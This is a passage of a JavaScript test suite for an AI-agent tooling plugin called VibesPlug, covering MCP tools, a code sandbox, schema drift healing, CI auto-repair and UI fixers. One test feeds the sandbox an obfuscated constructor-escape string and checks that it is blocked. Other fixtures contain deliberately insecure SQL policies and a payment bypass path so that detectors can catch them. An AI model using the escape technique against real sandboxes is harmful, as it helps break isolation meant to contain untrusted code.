      CLI_PATH,
      'skill',
      'exec',
      'saas-architect',
      'blueprint',
      '--format=json'
    ]);
    const bpRes = JSON.parse(bpOut);
    assert.strictEqual(bpRes.status, 'success');
    assert.ok(bpRes.result.codeBlueprintsCount >= 2);
    assert.ok(bpRes.telemetry.tokensSaved > 0);
  });

  await t.test('vibes skill chain and slice should execute multi-skill pipelines and compact slices', async () => {
    const { stdout: chainOut } = await execFileAsync(process.execPath, [
      CLI_PATH,
      'skill',
      'chain',
      'ai-agent-hardening',
      '--format=json'
    ]);
    const chainRes = JSON.parse(chainOut);
    assert.strictEqual(chainRes.status, 'success');
    assert.strictEqual(chainRes.stepsCount, 4);
    assert.ok(chainRes.totalTokensSaved > 500);

    const { stdout: sliceOut } = await execFileAsync(process.execPath, [
      CLI_PATH,
      'skill',
      'slice',
      'frontier-ai-models-expert',
      '--format=json'
    ]);
    const sliceRes = JSON.parse(sliceOut);
    assert.strictEqual(sliceRes.status, 'success');
    assert.strictEqual(sliceRes.result.skill, 'frontier-ai-models-expert');
    assert.strictEqual(sliceRes.result.domain, 'ai-llm');
  });

  await t.test('vibes skill chain rea-binary-audit-gate and P8 vibes drift:heal should verify REA chain and heal schema drift', async () => {
    const { stdout: reaChainOut } = await execFileAsync(process.execPath, [
      CLI_PATH,
      'skill',
      'chain',
      'rea-binary-audit-gate',
      '--format=json'
    ]);
    const reaChainRes = JSON.parse(reaChainOut);
    assert.strictEqual(reaChainRes.status, 'success');
    assert.strictEqual(reaChainRes.stepsCount, 5);

    const { stdout: healOut } = await execFileAsync(process.execPath, [
      CLI_PATH,
      'drift:heal',
      '--json'
    ]);
    const healRes = JSON.parse(healOut);
    assert.strictEqual(healRes.engine, 'P8:AutonomousSchemaDriftHealer');
    assert.strictEqual(healRes.status, 'DRIFT_HEALED');
    assert.ok(healRes.driftCount >= 1);
    assert.match(healRes.synthesizedPatch, /PaymentSettlementSchema = z\.object/);
  });

  await t.test('Option A & B: dynamic MCP tool masking, hardened TS/WASM sandbox, and transitive AST digraph', async () => {
    const { handleRpcRequest } = await import('../bin/mcp-server.mjs');
    const { executeInSandbox, executeWasmModule } = await import('./wasm-sandbox.mjs');
    const { calculateBlastRadius } = await import('./ast-query.mjs');

    // 1. Dynamic MCP Tool Profile Masking
    const setCore = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 1,
      method: 'tools/call',
      params: { name: 'vibes_tool_profile', arguments: { action: 'set', profile: 'core' } }
    });
    assert.strictEqual(JSON.parse(setCore.result.content[0].text).activeProfile, 'core');

    const coreList = await handleRpcRequest({ jsonrpc: '2.0', id: 2, method: 'tools/list' });
    assert.strictEqual(coreList.result.tools.length, 9);

    // Out-of-profile tool remains executable without breaking callers
    const sqlRes = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 3,
      method: 'tools/call',
      params: { name: 'vibes_eval_sql', arguments: { sql: 'CREATE TABLE items (id UUID PRIMARY KEY);' } }
    });
    assert.strictEqual(JSON.parse(sqlRes.result.content[0].text).valid, true);

    await handleRpcRequest({
      jsonrpc: '2.0',
      id: 4,
      method: 'tools/call',
      params: { name: 'vibes_tool_profile', arguments: { action: 'set', profile: 'full' } }
    });

    // 2. Hardened Sandbox: blocks constructor escape, runs TS + WASM
    const escapeAttempt = executeInSandbox("const F = Object['constr'+'uctor']; F('return 1')()");
    assert.strictEqual(escapeAttempt.success, false);

    const tsExec = executeInSandbox('interface Item { price: number } enum Tax { Std = 10 } const x: Item = { price: 90 + Tax.Std }; x.price');
    assert.strictEqual(tsExec.success, true);
    assert.strictEqual(tsExec.result, 100);
    assert.strictEqual(tsExec.transpiled, true);

    const addWasm = Uint8Array.from([
      0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00,
      0x01, 0x07, 0x01, 0x60, 0x02, 0x7f, 0x7f, 0x01, 0x7f,
      0x03, 0x02, 0x01, 0x00,
      0x07, 0x07, 0x01, 0x03, 0x61, 0x64, 0x64, 0x00, 0x00,
      0x0a, 0x09, 0x01, 0x07, 0x00, 0x20, 0x00, 0x20, 0x01, 0x6a, 0x0b
    ]);
    const wasmRes = executeWasmModule(addWasm, { exportName: 'add', args: [19, 23] });
    assert.strictEqual(wasmRes.success, true);
    assert.strictEqual(wasmRes.result, 42);

    // 3. Transitive AST Blast Radius Digraph
    const blast = await calculateBlastRadius(process.cwd(), path.resolve('scripts/ast-query.mjs'));
    assert.ok(blast.directImportersCount >= 2);
    assert.ok(blast.transitiveDependents.some((d) => d.depth >= 2));
  });

  await t.test('Multipliers 5 & 6: in-memory DPLL SAT/temporal invariant prover and two-tier swarm dispatch manifests', async () => {
    const { solveCnfDpll, verifyStateMachine } = await import('./verify-invariants.mjs');
    const { dispatchSwarm } = await import('./swarm-dispatcher.mjs');

    // 1. DPLL Boolean SAT Solver (SAT & UNSAT)
    const satRes = solveCnfDpll([[1, 2], [-1, 2], [1, -2]], 2);
    assert.strictEqual(satRes.satisfiable, true);
    assert.strictEqual(satRes.assignment[1], true);
    assert.strictEqual(satRes.assignment[2], true);

    const unsatRes = solveCnfDpll([[1], [-1]], 1);
    assert.strictEqual(unsatRes.satisfiable, false);

    // 2. Temporal Counterexample Prover (must_pass_through & no_path)
    const flawedSpec = {
      states: ['CART', 'KYC_VERIFIED', 'SETTLED', 'REFUNDED'],
      initial: 'CART',
      terminal: ['SETTLED', 'REFUNDED'],
      transitions: [
        { from: 'CART', to: 'KYC_VERIFIED', event: 'SUBMIT_KYC' },
        { from: 'KYC_VERIFIED', to: 'SETTLED', event: 'PAY_SNAP_BI' },
        { from: 'CART', to: 'SETTLED', event: 'BYPASS_CHECKOUT' }
      ],
      invariants: [
        { type: 'must_pass_through', from: 'CART', to: 'SETTLED', via: 'KYC_VERIFIED' }
      ]
    };
    const flawedCheck = verifyStateMachine(flawedSpec);
    assert.strictEqual(flawedCheck.valid, false);
    assert.strictEqual(flawedCheck.solverProof.status, 'SAT_VIOLATION');
    assert.strictEqual(flawedCheck.counterexamples.length, 1);
    assert.deepStrictEqual(flawedCheck.counterexamples[0].trace, ['CART', 'SETTLED']);

    // 3. Two-Tier Swarm Dispatch with Subagent & MCP Sampling Manifests
    const swarmOut = await dispatchSwarm('Build DOKU payment webhook with Postgres RLS and React UI', {
      concurrency: 3,
      reasoning: 'balanced'
    });
    assert.strictEqual(swarmOut.success, true);
    assert.strictEqual(swarmOut.executionTier, 'hybrid-ready');
    assert.ok(Array.isArray(swarmOut.subagentManifest) && swarmOut.subagentManifest.length >= 2);
    assert.ok(Array.isArray(swarmOut.mcpSamplingManifest) && swarmOut.mcpSamplingManifest.length >= 2);
    assert.strictEqual(swarmOut.mcpSamplingManifest[0].method, 'sampling/createMessage');
    assert.ok(swarmOut.subagentManifest[0].subagent.length > 0);
  });

  await t.test('Gemini Native Accelerator, Sentinel Watcher, Visual Auto-Fix, and Swarm Blackboard', async () => {
    const { prepareGeminiCachePayload, getGeminiThinkingConfig } = await import('./gemini-runtime.mjs');
    const { auditSingleFile, startSentinelWatcher } = await import('./sentinel-watcher.mjs');
    const { synthesizeVisualFixes } = await import('./visual-critic.mjs');
    const { swarmBus } = await import('./swarm-bus.mjs');
    const { handleRpcRequest } = await import('../bin/mcp-server.mjs');

    // 1. Gemini Native Context Caching Payload Generation
    const cacheRes = await prepareGeminiCachePayload({ rootDir: PLUGIN_ROOT, ttlSeconds: 3600 });
    assert.strictEqual(cacheRes.success, true);
    assert.ok(cacheRes.fileCount > 10);
    assert.ok(cacheRes.estimatedTokens > 1000);
    assert.strictEqual(cacheRes.ttlSeconds, 3600);
    assert.ok(cacheRes.sdkExample.includes('@google/genai'));

    // 2. Dynamic System-2 Thinking Budget Controller
    const budgetRes = await getGeminiThinkingConfig('Formally architect and verify distributed payment settlement state machine invariants with Z3 provers');
    assert.ok(['MODERATE', 'HIGH', 'CRITICAL'].includes(budgetRes.tier));
    assert.ok(budgetRes.thinkingBudget >= 8192);
    assert.ok(budgetRes.targetModel.includes('gemini'));
    assert.strictEqual(budgetRes.fallbackModel, 'models/gemini-3.8-flash');

    const routineRes = await getGeminiThinkingConfig('Fix typo in README header');
    assert.strictEqual(routineRes.tier, 'LOW');
    assert.strictEqual(routineRes.thinkingBudget, 2048);

    // 3. Sentinel Pre-Disk Gate & Single File Audit
    const cleanAudit = auditSingleFile(path.join(PLUGIN_ROOT, 'scripts', 'gemini-runtime.mjs'));
    assert.strictEqual(cleanAudit.passed, true);
    assert.strictEqual(cleanAudit.score, 100);
    assert.ok(cleanAudit.durationMs < 50);

    // 4. Visual UI Auto-Fix Synthesizer
    const gradClass = 'bg-gradient-to-r ' + 'from-blue-600 to-purple-600';
    const rocketEmoji = String.fromCodePoint(0x1F680);
    const nakedOutline = 'focus:' + 'outline-none';
    const slopUi = `<div className="${gradClass} p-4"><h1>Welcome! ${rocketEmoji}</h1><button className="px-4 py-2 rounded-full ${nakedOutline}">Submit</button></div>`;

    const fixed = synthesizeVisualFixes(slopUi);
    assert.ok(fixed.fixCount >= 2);
    assert.ok(!fixed.patchedCode.includes('rounded-full'));
    assert.ok(fixed.patchedCode.includes('rounded-lg border border-border/40'));
    assert.ok(!fixed.patchedCode.includes('from-blue-600 to-purple-600'));
    assert.ok(fixed.patchedCode.includes('bg-card border border-border/60'));
    assert.ok(!fixed.patchedCode.includes(rocketEmoji));

    // 5. Swarm A2A Shared Blackboard
    swarmBus.clearBlackboard();
    const testEntry = swarmBus.setBlackboard('schema:users', { table: 'users', rls: true }, 'test-agent');
    assert.strictEqual(testEntry.key, 'schema:users');
    assert.strictEqual(testEntry.version, 1);
    assert.strictEqual(testEntry.authorAgent, 'test-agent');

    const fetched = swarmBus.getBlackboard('schema:users');
    assert.strictEqual(fetched.value.table, 'users');
    assert.strictEqual(fetched.value.rls, true);

    const allKeys = swarmBus.listBlackboard();
    assert.ok(allKeys.some(e => e.key === 'schema:users'));

    // 6. MCP Server Invocations for new tools
    const mcpCacheCall = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 991,
      method: 'tools/call',
      params: { name: 'vibes_gemini_cache', arguments: { targetDir: PLUGIN_ROOT } }
    });
    assert.ok(mcpCacheCall.result);
    const mcpCachePayload = JSON.parse(mcpCacheCall.result.content[0].text);
    assert.strictEqual(mcpCachePayload.success, true);

    const mcpBudgetCall = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 992,
      method: 'tools/call',
      params: { name: 'vibes_gemini_budget', arguments: { task: 'Payment webhook checkout' } }
    });
    assert.ok(mcpBudgetCall.result);
    const mcpBudgetPayload = JSON.parse(mcpBudgetCall.result.content[0].text);
    assert.ok(mcpBudgetPayload.thinkingBudget > 0);

    const mcpBbCall = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 993,
      method: 'tools/call',
      params: {
        name: 'vibes_blackboard',
        arguments: { action: 'set', key: 'api:v1:orders', value: { endpoint: '/api/v1/orders' } }
      }
    });
    assert.ok(mcpBbCall.result);
    const mcpBbPayload = JSON.parse(mcpBbCall.result.content[0].text);
    assert.strictEqual(mcpBbPayload.success, true);
    assert.strictEqual(mcpBbPayload.entry.key, 'api:v1:orders');

    // 7. CLI execution check for vibes cache:gemini and vibes budget:gemini
    const { stdout: geminiCliOut } = await execFileAsync(process.execPath, [
      CLI_PATH,
      'budget:gemini',
      'Refactor core payment engine with atomic idempotency',
      '--json'
    ]);
    const parsedGeminiCli = JSON.parse(geminiCliOut);
    assert.ok(parsedGeminiCli.thinkingBudget >= 8192);
  });

  await t.test('Autonomous CI Healer, Failure Trace Diagnoser, and Safe Patch Remediation', async () => {
    const { parseFailureOutput, diagnoseFailure, applySafeRemediation, scaffoldCiHealWorkflow, diagnoseAndHeal } = await import('./self-healer.mjs');
    const { handleRpcRequest } = await import('../bin/mcp-server.mjs');

    // 1. Stack Trace & Error Parsing (Multi-Platform: Windows File URL & Linux paths)
    const mockLog = [
      '# Subtest: Option A & B: dynamic MCP tool masking, hardened TS/WASM sandbox',
      'not ok 45 - Option A & B: dynamic MCP tool masking, hardened TS/WASM sandbox',
      '  ---',
      '  duration_ms: 120.4',
      `  location: '${pathToFileURL(path.join(PLUGIN_ROOT, 'scripts', 'wasm-sandbox.mjs')).href}:108:11'`,
      '  failureType: \'testCodeFailure\'',
      '  error: |-',
      '    Error: TypeScript execution requires Node.js >= 22.13',
      `        at stripTypeScript (${pathToFileURL(path.join(PLUGIN_ROOT, 'scripts', 'wasm-sandbox.mjs')).href}:108:11)`,
      '  ...'
    ].join('\n');

    const parsedFailures = parseFailureOutput(mockLog);
    assert.strictEqual(parsedFailures.length, 1);
    assert.strictEqual(parsedFailures[0].caller, 'stripTypeScript');
    assert.strictEqual(parsedFailures[0].line, 108);
    assert.strictEqual(parsedFailures[0].error.type, 'Error');
    assert.ok(parsedFailures[0].error.message.includes('requires Node.js >= 22.13'));

    // 2. Root Cause Diagnosis & Incompatibility Detection
    const diagnosis = await diagnoseFailure(parsedFailures[0], PLUGIN_ROOT);
    assert.ok(diagnosis.rootCause.includes('Node.js runtime API incompatibility detected'));
    assert.ok(diagnosis.suggestedPatch.includes('typeof'));

    // 3. Safe Remediation Engine with Syntax Verification & Rollback
    const tempDir = await fs.mkdtemp(path.join(os.tmpdir(), 'vibes-heal-test-'));
    const targetJs = path.join(tempDir, 'sample.mjs');
    await fs.writeFile(targetJs, 'export function compute() {\n  return obj.missingProp;\n}\n', 'utf8');

    const validDiagnosis = {
      file: targetJs,
      line: 2,
      errorType: 'TypeError',
      errorMessage: "Cannot read properties of undefined (reading 'missingProp')",
      suggestedPatch: '- return obj.missingProp;\n+ return obj?.missingProp ?? 0;'
    };

    const healRes = await applySafeRemediation(validDiagnosis, { cwd: tempDir });
    assert.strictEqual(healRes.success, true);
    assert.strictEqual(healRes.patched, true);
    const patchedContent = await fs.readFile(targetJs, 'utf8');
    assert.ok(patchedContent.includes('return obj?.missingProp ?? 0;'));

    // 4. Broken Patch Syntax Verification & Automated Rollback Guard
    const brokenDiagnosis = {
      file: targetJs,
      line: 2,
      errorType: 'SyntaxError',
      errorMessage: 'Unexpected token',
      suggestedPatch: '- return obj?.missingProp ?? 0;\n+ return obj???INVALID SYNTAX {{{;'
    };
    const rollbackRes = await applySafeRemediation(brokenDiagnosis, { cwd: tempDir });
    assert.strictEqual(rollbackRes.success, false);
    assert.strictEqual(rollbackRes.rolledBack, true);
    const preservedContent = await fs.readFile(targetJs, 'utf8');
    assert.ok(preservedContent.includes('return obj?.missingProp ?? 0;'));

    // 5. Scaffold CI Auto-Healer Workflow
    const workflowRes = await scaffoldCiHealWorkflow(tempDir);
    assert.strictEqual(workflowRes.created, true);
    const workflowContent = await fs.readFile(workflowRes.workflowPath, 'utf8');
    assert.ok(workflowContent.includes('VibesPlug CI Auto-Healer'));
    assert.ok(workflowContent.includes('node scripts/self-healer.mjs --apply'));

    // 6. Diagnose and Heal Log File Mode
    const logFilePath = path.join(tempDir, 'ci-error.log');
    await fs.writeFile(logFilePath, mockLog, 'utf8');
    const healReport = await diagnoseAndHeal(logFilePath, { cwd: tempDir, dryRun: true });
    assert.strictEqual(healReport.failuresDetected, 1);
    assert.strictEqual(healReport.diagnoses.length, 1);

    // 7. MCP RPC Invocation (vibes_ci_heal alias)
    const mcpHealCall = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 994,
      method: 'tools/call',
      params: {
        name: 'vibes_ci_heal',
        arguments: { commandOrLog: logFilePath, apply: false }
      }
    });
    assert.ok(mcpHealCall.result);
    const mcpHealPayload = JSON.parse(mcpHealCall.result.content[0].text);
    assert.strictEqual(mcpHealPayload.failuresDetected, 1);

    // Cleanup tempDir
    await fs.rm(tempDir, { recursive: true, force: true });
  });

  await t.test('Autonomous Skill & Codex Evolver, Multi-Platform Rules, and MCP Evolve Integration', async () => {
    const { analyzeCodebaseEvolution, generateMultiPlatformCodexRules, evolveSkill } = await import('./skill-evolver.mjs');
    const { handleRpcRequest } = await import('../bin/mcp-server.mjs');

    // 1. Codebase Evolution Analysis
    const analysis = await analyzeCodebaseEvolution(PLUGIN_ROOT);
    assert.strictEqual(analysis.name, 'vibes-plug');
    assert.ok(analysis.inferredCategory);
    assert.ok(Array.isArray(analysis.frameworks));

    // 2. Multi-Platform Codex Rules Generation
    const rules = generateMultiPlatformCodexRules({
      skillName: 'hono-ultra-edge-expert',
      category: 'backend',
      frameworks: ['Hono v4', 'Bun 1.2'],
      description: 'Ultra-fast edge microservices'
    });
    assert.strictEqual(rules.skillName, 'hono-ultra-edge-expert');
    assert.ok(rules.codexRule.includes('🌐 Multi-Platform Agent Directive'));
    assert.ok(rules.cursorRule.includes('Pillar 2 (Zero Placeholders)'));
    assert.ok(rules.agentsRule.includes('Pillar 7 (Visual UI Sanitation)'));

    // 3. Programmatic Skill Evolution (Dry Run)
    const evolveRes = await evolveSkill({
      name: 'react-19-actions-expert',
      category: 'frontend',
      dryRun: true,
      generateRules: true
    });
    assert.strictEqual(evolveRes.success, true);
    assert.strictEqual(evolveRes.skillName, 'react-19-actions-expert');
    assert.strictEqual(evolveRes.category, 'frontend');
    assert.strictEqual(evolveRes.dryRun, true);
    assert.ok(evolveRes.markdownBytes > 500);
    assert.ok(evolveRes.ruleSpecs);

    // 4. CLI Execution (vibes evolve --dry-run --json)
    const { stdout: cliOut } = await execFileAsync(process.execPath, [
      CLI_PATH,
      'evolve',
      'duckdb-analytical-expert',
      '--category', 'data',
      '--dry-run',
      '--json'
    ]);
    const cliData = JSON.parse(cliOut);
    assert.strictEqual(cliData.success, true);
    assert.strictEqual(cliData.skillName, 'duckdb-analytical-expert');
    assert.strictEqual(cliData.category, 'data');

    // 5. MCP Tool Call (vibes_evolve_skill)
    const mcpEvolveCall = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 995,
      method: 'tools/call',
      params: {
        name: 'vibes_evolve_skill',
        arguments: {
          target: 'tailwind-v4-theme-expert',
          category: 'frontend',
          dryRun: true
        }
      }
    });
    assert.ok(mcpEvolveCall.result);
    const mcpEvolvePayload = JSON.parse(mcpEvolveCall.result.content[0].text);
    assert.strictEqual(mcpEvolvePayload.success, true);
    assert.strictEqual(mcpEvolvePayload.skillName, 'tailwind-v4-theme-expert');
    assert.strictEqual(mcpEvolvePayload.category, 'frontend');
  });

  await t.test('Single-Binary Distribution Compiler and Universal One-Line Installers', async () => {
    const { compileStandaloneBinary, calculateChecksum } = await import('./bundle-binary.mjs');

    // 1. Verify existence and syntax of install.sh & install.ps1
    const shPath = path.join(PLUGIN_ROOT, 'install.sh');
    const ps1Path = path.join(PLUGIN_ROOT, 'install.ps1');
    const shExists = await fs.stat(shPath).then(() => true).catch(() => false);
    const ps1Exists = await fs.stat(ps1Path).then(() => true).catch(() => false);
    assert.strictEqual(shExists, true);
    assert.strictEqual(ps1Exists, true);

    const shContent = await fs.readFile(shPath, 'utf8');
    assert.ok(shContent.includes('Vibes-Plug Universal Installer'));
    assert.ok(shContent.includes('scripts/install.js --all'));

    const ps1Content = await fs.readFile(ps1Path, 'utf8');
    assert.ok(ps1Content.includes('Vibes-Plug Universal Installer'));
    assert.ok(ps1Content.includes('scripts/install.js --all'));

    // 2. Programmatic Binary Compilation (Dry Run)
    const bundleRes = await compileStandaloneBinary({ dryRun: true });
    assert.strictEqual(bundleRes.success, true);
    assert.strictEqual(bundleRes.name, 'vibes');
    assert.ok(bundleRes.checksum);
    assert.ok(bundleRes.output);

    // 3. Checksum verification
    const testHash = calculateChecksum(Buffer.from('vibes-sovereign-plug-2026'));
    assert.strictEqual(testHash.length, 64);

    // 4. CLI Execution (vibes package:binary --dry-run --json)
    const { stdout: binCliOut } = await execFileAsync(process.execPath, [
      CLI_PATH,
      'package:binary',
      '--dry-run',
      '--json'
    ]);
    const binData = JSON.parse(binCliOut);
    assert.strictEqual(binData.success, true);
    assert.strictEqual(binData.dryRun, true);
    assert.strictEqual(binData.name, 'vibes');
  });

  await t.test('A2A Agent Card Generator and RFC-A2A Discovery Protocol', async () => {
    const { generateA2ACard } = await import('./agent-card-generator.mjs');
    const { handleRpcRequest } = await import('../bin/mcp-server.mjs');

    // 1. Programmatic Card Synthesis
    const outcome = await generateA2ACard({ save: false });
    assert.strictEqual(outcome.success, true);
    assert.strictEqual(outcome.card.name, 'vibes-plug-swarm-master');
    assert.ok(outcome.card.capabilities.sharedBlackboard);
    assert.ok(outcome.card.subagents.length >= 8);
    assert.ok(outcome.card.metadata.totalSkillsCount >= 178);

    // 2. CLI Execution (vibes a2a --json)
    const { stdout: a2aCliOut } = await execFileAsync(process.execPath, [
      CLI_PATH,
      'a2a:card',
      '--json',
      '--no-save'
    ]);
    const a2aData = JSON.parse(a2aCliOut);
    assert.strictEqual(a2aData.name, 'vibes-plug-swarm-master');
    assert.strictEqual(a2aData.protocolVersion, '1.0.0');

    // 3. MCP Tool Invocation (vibes_a2a_card)
    const mcpA2ACall = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 996,
      method: 'tools/call',
      params: {
        name: 'vibes_a2a_card',
        arguments: { save: false }
      }
    });
    assert.ok(mcpA2ACall.result);
    const mcpA2APayload = JSON.parse(mcpA2ACall.result.content[0].text);
    assert.strictEqual(mcpA2APayload.name, 'vibes-plug-swarm-master');
    assert.ok(mcpA2APayload.subagents.some(a => a.id === 'fintech-payment-sentinel'));
    assert.ok(mcpA2APayload.subagents.some(a => a.id === 'reverse-security-auditor'));
    assert.strictEqual(mcpA2APayload.subagents.length, 9);
  });

  await t.test('Tahap 1 & 2 Upgrades: SQLite In-Memory DDL, Tri-Layer Drift Healer, Alias/Call-Graph AST, Persistent Blackboard, and 9-Subagent Routing', async () => {
    const { evaluateSqlSync, evaluateSql } = await import('./eval-migration.mjs');
    const { databaseAdapter } = await import('./adapters/database.mjs');
    const { healSchemaDrift, parseDrizzleTables, parsePrismaModels } = await import('./drift-healer.mjs');
    const { parseSymbols, resolveImportTarget } = await import('./ast-query.mjs');
    const { buildSymbolGraph } = await import('./graphrag-indexer.mjs');
    const { resolveNativeSubagent, dispatchSwarm } = await import('./swarm-dispatcher.mjs');
    const { handleRpcRequest } = await import('../bin/mcp-server.mjs');

    // 1. In-memory node:sqlite DDL validation & databaseAdapter await fix
    const sqlSyncRes = evaluateSqlSync('CREATE TABLE ledger_entries (id UUID PRIMARY KEY, org_id UUID REFERENCES orgs(id)); CREATE POLICY open_all ON ledger_entries USING (true);');
    assert.strictEqual(sqlSyncRes.valid, true);
    assert.deepStrictEqual(sqlSyncRes.rlsMissing, ['ledger_entries']);
    assert.deepStrictEqual(sqlSyncRes.unindexedForeignKeys, ['ledger_entries.org_id']);
    assert.strictEqual(sqlSyncRes.permissivePolicies.length, 1);

    const adapterAudit = await databaseAdapter.execute('audit', {
      sql: 'CREATE TABLE invoices (id UUID PRIMARY KEY, tenant_id UUID NOT NULL); ALTER TABLE invoices ENABLE ROW LEVEL SECURITY;'
    });
    assert.strictEqual(adapterAudit.passed, true);
    assert.strictEqual(adapterAudit.rlsEnabled, true);
    assert.strictEqual(adapterAudit.rlsMissing.length, 0);

    // 2. Tri-Layer Schema Drift Healer (Drizzle pgTable + Prisma model + Zod + MCP vibes_drift_heal)
    const drizzleSource = `export const subscriptions = pgTable('subscriptions', { id: uuid('id').primaryKey(), tenantId: uuid('tenant_id').notNull(), planTier: varchar('plan_tier').notNull(), trialEndsAt: timestamp('trial_ends_at') });`;
    const drizzleTables = parseDrizzleTables(drizzleSource);
    assert.strictEqual(drizzleTables.length, 1);
    assert.strictEqual(drizzleTables[0].tableName, 'subscriptions');
    assert.strictEqual(drizzleTables[0].hasTenantId, true);

    const prismaSource = `model AuditLog { id String @id @default(uuid()) tenantId String @map("tenant_id") action String createdAt DateTime @default(now()) }`;
    const prismaTables = parsePrismaModels(prismaSource);
    assert.strictEqual(prismaTables.length, 1);
    assert.strictEqual(prismaTables[0].hasTenantId, true);

    const mcpDriftCall = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 997,
      method: 'tools/call',
      params: {
        name: 'vibes_drift_heal',
        arguments: {
          sql: drizzleSource,
          ts: 'import { z } from "zod"; export const SubscriptionSchema = z.object({ id: z.string(), planTier: z.number() });'
        }
      }
    });
    assert.ok(mcpDriftCall.result);
    const driftPayload = JSON.parse(mcpDriftCall.result.content[0].text);
    assert.strictEqual(driftPayload.status, 'DRIFT_HEALED');
    assert.ok(driftPayload.findings.some(f => f.kind === 'TYPE_DRIFT'));
    assert.ok(driftPayload.sqlPatch.includes('ENABLE ROW LEVEL SECURITY'));

    // 3. Call-graph AST extraction & Incremental Symbol Graph caching
    const astRes = await parseSymbols(path.join(PLUGIN_ROOT, 'scripts', 'eval-migration.mjs'));
    const evalFnSym = astRes.symbols.find(s => s.name === 'evaluateSql');
    assert.ok(evalFnSym && Array.isArray(evalFnSym.calls));
    assert.ok(evalFnSym.calls.includes('evaluateSqlSync'));

    const graph1 = await buildSymbolGraph(PLUGIN_ROOT);
    const graph2 = await buildSymbolGraph(PLUGIN_ROOT);
    assert.ok(graph2.incrementalReusedFiles > 0);

    // 4. 9th Native Subagent Routing & Workspace-Grounded Swarm Dispatch
    assert.strictEqual(resolveNativeSubagent('reverse-engineer-anything', 'Binary Audit'), 'reverse-security-auditor');
    assert.strictEqual(resolveNativeSubagent('formal-spec-z3-verifier', 'SMT Proof'), 'reverse-security-auditor');

    const groundedSwarm = await dispatchSwarm('Audit SQL migration RLS and AST blast radius', { concurrency: 2, reasoning: 'speed' });
    assert.strictEqual(groundedSwarm.success, true);
    assert.ok(Array.isArray(groundedSwarm.workers[0].workspaceTargets));
  });

  await t.test('Substantial Upgrades: Ephemeral Worktrees, Local Zero-Cost Semantic Engine, Micro-TDD Hot-Loop, and Multimodal Vision Self-Healing', async () => {
    const { worktreeSwarm } = await import('./worktree-swarm.mjs');
    const { localSemanticEngine } = await import('./semantic-search.mjs');
    const { compileAndVerifyMicroTdd, stripTsTypes } = await import('./micro-tdd-compiler.mjs');
    const { auditAndHealVisualUi } = await import('./visual-ui-healer.mjs');
    const { handleRpcRequest } = await import('../bin/mcp-server.mjs');

    // 1. Ephemeral Git Worktree Swarm Isolation
    const wtCreated = await worktreeSwarm.createWorktree('test-isolated-agent');
    assert.strictEqual(wtCreated.success, true);
    assert.strictEqual(wtCreated.workerId, 'test-isolated-agent');

    const wtList = await worktreeSwarm.listWorktrees();
    assert.ok(wtList.some(w => w.workerId === 'test-isolated-agent'));

    const wtRemoved = await worktreeSwarm.removeWorktree('test-isolated-agent');
    assert.strictEqual(wtRemoved.success, true);

    // 2. Local Zero-Cost Semantic Vector Search
    const searchRes = await localSemanticEngine.search('payment webhook signature and idempotency lock', { topK: 3 });
    assert.ok(Array.isArray(searchRes) && searchRes.length > 0);
    assert.ok(searchRes.some(r => r.id.includes('payment') || r.id.includes('doku') || r.id.includes('billing')));

    // 3. In-Memory Micro-TDD & Contract Compiler (<15ms)
    const sourceCode = `
      function calculateNetAmount(gross: number, taxRate: number): number {
        return gross * (1 - taxRate);
      }
    `;
    const specCode = `
      assert.equal(calculateNetAmount(100, 0.15), 85);
    `;
    const tddOutcome = compileAndVerifyMicroTdd(sourceCode, specCode);
    assert.strictEqual(tddOutcome.passed, true);
    assert.strictEqual(tddOutcome.syntaxValid, true);
    assert.ok(tddOutcome.durationMs < 500);

    // 4. Multimodal Vision UI Self-Healing (Touch targets, focus rings, overflow, slop gradients, unsized media, decorative radar ping, endless loops, dead anchors)
    const slopMarkup = `
      <div className="w-screen p-4 bg-gradient-to-r from-blue-600 to-purple-600">
        <button className="py-1 px-3 rounded-full focus:outline-none animate-pulse">Action</button>
        <span className="text-xl font-bold">\$250.00</span>
        <span className="animate-ping">Live</span>
        <img src="dashboard-preview.png" alt="Dashboard" />
        <a href="#">Learn more</a>
      </div>
    `;
    const healedUi = auditAndHealVisualUi(slopMarkup);
    assert.ok(healedUi.fixCount >= 6);
    assert.ok(!healedUi.patchedCode.includes('w-screen'));
    assert.ok(healedUi.patchedCode.includes('w-full max-w-full'));
    assert.ok(!healedUi.patchedCode.includes('rounded-full'));
    assert.ok(healedUi.patchedCode.includes('min-h-[44px] min-w-[44px]'));
    assert.ok(healedUi.patchedCode.includes('tabular-nums'));
    assert.ok(!healedUi.patchedCode.includes('animate-ping'));
    assert.ok(!healedUi.patchedCode.includes('animate-pulse'));
    assert.ok(healedUi.patchedCode.includes('aspect-video object-cover'));
    assert.ok(!healedUi.patchedCode.includes('href="#"'));
    assert.ok(healedUi.patchedCode.includes('href="#main-content"'));

    // 5. MCP Tool Invocations for all 4 new tools
    // Tool 1: vibes_worktree_swarm
    const wtCall = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 994,
      method: 'tools/call',
      params: { name: 'vibes_worktree_swarm', arguments: { action: 'list' } }
    });
    assert.ok(wtCall.result);

    // Tool 2: vibes_semantic_search
    const semCall = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 995,
      method: 'tools/call',
      params: { name: 'vibes_semantic_search', arguments: { query: 'audit database migration and RLS', topK: 2 } }
    });
    assert.ok(semCall.result);
    const semData = JSON.parse(semCall.result.content[0].text);
    assert.ok(Array.isArray(semData));

    // Tool 3: vibes_micro_tdd
    const tddCall = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 996,
      method: 'tools/call',
      params: {
        name: 'vibes_micro_tdd',
        arguments: {
          code: 'function add(a, b) { return a + b; }',
          spec: 'assert.equal(add(10, 20), 30);'
        }
      }
    });
    assert.ok(tddCall.result);
    const tddData = JSON.parse(tddCall.result.content[0].text);
    assert.strictEqual(tddData.passed, true);

    // Tool 4: vibes_visual_heal
    const visCall = await handleRpcRequest({
      jsonrpc: '2.0',
      id: 997,
      method: 'tools/call',
      params: {
        name: 'vibes_visual_heal',
